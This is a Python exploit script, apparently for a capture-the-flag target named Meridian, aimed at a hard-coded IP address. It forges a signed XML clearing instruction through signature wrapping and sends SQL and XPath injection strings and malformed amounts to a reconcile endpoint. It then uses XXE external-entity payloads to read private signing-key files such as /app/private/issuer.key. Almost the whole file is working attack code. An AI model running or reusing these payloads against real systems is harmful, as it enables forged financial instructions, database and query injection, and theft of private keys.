#!/usr/bin/env python3
"""Stage25: bounded Meridian CTF evidence probes. No commit, no raw XML or keys logged."""
import html, json, os, re, time, urllib.request, urllib.error
HOST=os.getenv('MERIDIAN_TARGET','http://89.108.127.99:8097').rstrip('/')
RECON='/api/imports/reconcile'; PREVIEW='/api/imports/preview'; DOC='/api/documents/CLR-2610-071.xml'
SIGN=re.compile(rb'<m:Instruction Id="INST-071-A">.*?</m:Instruction>',re.S)
FLAG=re.compile(rb'CTF365\\{[^}\\r\\n]{1,250}\\}')
DTD=b'<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd">'
STATE={'last':0.,'request_count':0}

def req(path,body=None):
    pause=13-(time.monotonic()-STATE['last'])
    if pause>0: time.sleep(pause)
    headers={'User-Agent':'Meridian-Stage25-Evidence/1.0','Accept':'application/json,application/xml,*/*'}
    if body is not None: headers['Content-Type']='application/xml'
    r=urllib.request.Request(HOST+path,data=body,headers=headers)
    STATE['last']=time.monotonic();STATE['request_count']+=1
    try:
        with urllib.request.urlopen(r,timeout=18) as z:status,data=z.status,z.read(100000)
    except urllib.error.HTTPError as z: status,data=z.code,z.read(100000)
    except Exception as e: return -1,{},('network: '+str(e)[:100]).encode()
    m=FLAG.search(data)
    if m: print('REAL_FLAG_FOUND:',m.group(0).decode('utf-8','replace'),flush=True)
    try: obj=json.loads(data)
    except ValueError: obj={}
    return status,obj,data

def active_xml(source,signed,account='OPS-DAILY-01',op='reconcile',amt='0.00'):
    fields=[('Batch','CLR-2610-071'),('Account',account),('Operation',op),('Amount',amt),('Currency','PLN')]
    attrs=b'<m:Instruction Id="INST-071-POST">'
    for key,v in fields:
        vv=html.escape(str(v),quote=False).encode('utf-8')
        attrs+=b'<m:'+key.encode()+b'>'+vv+b'</m:'+key.encode()+b'>'
    attrs+=b'</m:Instruction>'
    old=b'<m:Operations>'+signed+b'</m:Operations>'
    assert source.count(old)==1 and source.count(b'<m:Extensions/>')==1
    out=source.replace(old,b'<m:Operations>'+attrs+b'</m:Operations>',1).replace(b'<m:Extensions/>',b'<m:Extensions><m:Archive>'+signed+b'</m:Archive></m:Extensions>',1)
    assert out.count(signed)==1
    return out

def xxe(source,path):
    assert DTD in source and b'&footer;' in source
    dtd=b'<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd" [<!ENTITY f SYSTEM "file://'+path.encode()+b'">]>'
    return source.replace(DTD,dtd,1).replace(b'&footer;',b'&f;',1)

def run():
    s,obj,source=req(DOC)
    if s!=200: print('GET failed:',s);return
    mo=SIGN.search(source)
    if not mo: print('signed node not found');return
    signed=mo.group(0)
    print('source loaded, bytes',len(source),'request',STATE['request_count'],flush=True)
    for name,args in [
        ('control_original',None),
        ('control_wrapped',{}),
        ('account_apostrophe',{'account':"OPS-DAILY-01'"}),
        ('account_sql_boolean',{'account':"OPS-DAILY-01' OR '1'='1"}),
        ('account_xpath_boolean',{'account':"OPS-DAILY-01' or 1=1 or 'a'='a"}),
        ('account_xpath_element',{'account':"'] | //* | //m:Account['"}),
        ('operation_apostrophe',{'op':"reconcile'"}),
        ('operation_sql_boolean',{'op':"reconcile' OR '1'='1"}),
        ('amount_nan',{'amt':'NaN'}),
        ('amount_negative',{'amt':'-1.00'}),
        ('amount_infinity',{'amt':'1e309'}),
        ('archive_release_normal',{'account':'ESCROW-AUDIT-71','op':'release'}),
    ]:
        body=source if args is None else active_xml(source,signed,**args)
        status,resp,raw=req(RECON,body)
        print('RECON',name,status,str(resp.get('detail') or resp.get('error') or '')[:130],'TOKEN',bool(resp.get('reconciliation_token')),flush=True)
        if status==429 or resp.get('reconciliation_token') or FLAG.search(raw):
            print('stop_recon',status);return
    for path in ['/app/private/issuer.key','/app/private/signing.key','/app/private/signing-key.pem','/app/private/issuer_private_key.pem']:
        status,resp,raw=req(PREVIEW,xxe(source,path))
        narr=resp.get('narrative','')
        if isinstance(narr,str):
            kind=('PEM_PRIVATE_KEY' if 'PRIVATE KEY-----' in narr else 'NONEMPTY_TEXT' if narr.strip() else 'EMPTY')
            clen=len(narr)
        else:kind='NOT_STRING';clen=0
        print('XXE_PEM_CHECK',path,status,kind,clen,'detail',str(resp.get('detail',''))[:100],flush=True)
        if status==429 or FLAG.search(raw):break
    print('done requests:',STATE['request_count'],flush=True)

if __name__=='__main__':run()
